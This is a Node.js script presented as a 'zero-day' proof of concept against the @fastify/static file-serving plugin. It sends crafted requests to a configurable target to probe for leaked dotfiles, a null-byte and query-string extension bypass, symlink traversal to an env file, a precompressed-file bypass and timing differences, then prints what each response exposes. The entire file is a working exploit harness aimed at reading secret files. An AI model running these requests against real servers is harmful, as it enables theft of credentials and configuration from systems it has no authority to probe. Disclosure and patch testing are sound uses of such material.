const http = require('http');

const BASE = process.env.TARGET || 'http://localhost:3456';

async function test(path, label) {
  return new Promise((resolve) => {
    const t0 = Date.now();
    http.get(BASE + path, (res) => {
      let data = '';
      res.on('data', c => data += c);
      res.on('end', () => resolve({ label, status: res.statusCode, ms: Date.now() - t0, len: data.length, preview: data.slice(0, 120) }));
    }).on('error', () => resolve({ label, status: 0, ms: 0, len: 0, preview: 'connection refused' }));
  });
}

async function main() {
  console.log('@fastify/static Zero-Day PoC');
  console.log('Target: ' + BASE + '\n');

  const tests = [
    { path: '/', label: 'FSV-003: Dir listing leaks dotfiles' },
    { path: '/secret.json', label: 'FSV-004: PreCompressed bypass' },
    { path: '/secret.json%00.html', label: 'FSV-001: Extension bypass (null byte)' },
    { path: '/secret.json?.html', label: 'FSV-001: Extension bypass (query string)' },
    { path: '/link_to_env', label: 'FSV-002: Symlink traversal' },
    { path: '/.hidden/config.json', label: 'Dotfile access (should be denied)' },
    { path: '/nonexistent', label: 'FSV-005: 404 timing baseline' },
    { path: '/index.html', label: 'FSV-005: 200 timing baseline' },
  ];

  for (const t of tests) {
    const r = await test(t.path, t.label);
    console.log(`[${r.status}] ${r.ms}ms  ${r.label}`);
    if (r.len > 0) console.log(`         ${r.preview}...`);
    console.log();
  }
}

main().catch(console.error);
